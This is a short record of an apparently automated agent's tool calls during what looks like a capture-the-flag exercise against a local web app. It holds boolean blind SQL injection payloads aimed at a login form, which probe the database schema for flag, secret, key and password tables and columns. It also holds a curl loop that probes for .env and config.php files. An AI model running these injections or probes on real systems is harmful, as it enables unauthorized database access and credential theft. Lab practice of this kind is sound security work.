# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"schema_flag_probe","params":{"concurrent":1,"form":{"password":"x","submit":"Login","username":"admin' AND {{params(e)}} -- -"},"fuzztag":true,"max-requests":8,"method":"POST","timeout":20,"url":"http://127.0.0.1:32938/index.php","variables":{"e":["(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())\u003e2","EXISTS(SELECT 1 FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%flag%')","EXISTS(SELECT 1 FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%secret%')","EXISTS(SELECT 1 FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%key%')","EXISTS(SELECT 1 FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%config%')","EXISTS(SELECT 1 FROM information_schema.columns WHERE table_schema=database() AND column_name LIKE '%flag%')","EXISTS(SELECT 1 FROM information_schema.columns WHERE table_schema=database() AND table_name='users' AND column_name LIKE '%pass%' AND column_name!='password')","database() LIKE '%payroll%'"]}},"reason":"布尔盲注探测是否存在 flag/secret 相关表或列及其他密码列","tool_name":"do_http_request"},{"identifier":"site_path_discovery","params":{"command":"for p in / robots.txt sitemap.xml index.php dashboard.php upload.php README.md .htaccess .env config.php; do code=$(curl -s -o /tmp/o.$$ -w '%{http_code} %{size_download} %{redirect_url}' -m 10 \"http://127.0.0.1:32938$p\"); echo \"$p -\u003e $code\"; head -c 300 /tmp/o.$$ | tr -d '\\n'; echo; done; rm -f /tmp/o.$$","timeout":120},"reason":"获取首页完整 HTML 与常见路径状态，寻找提示或未授权上传入口","tool_name":"bash"}],"identifier":"schema_flag_probe_and_paths"}
```

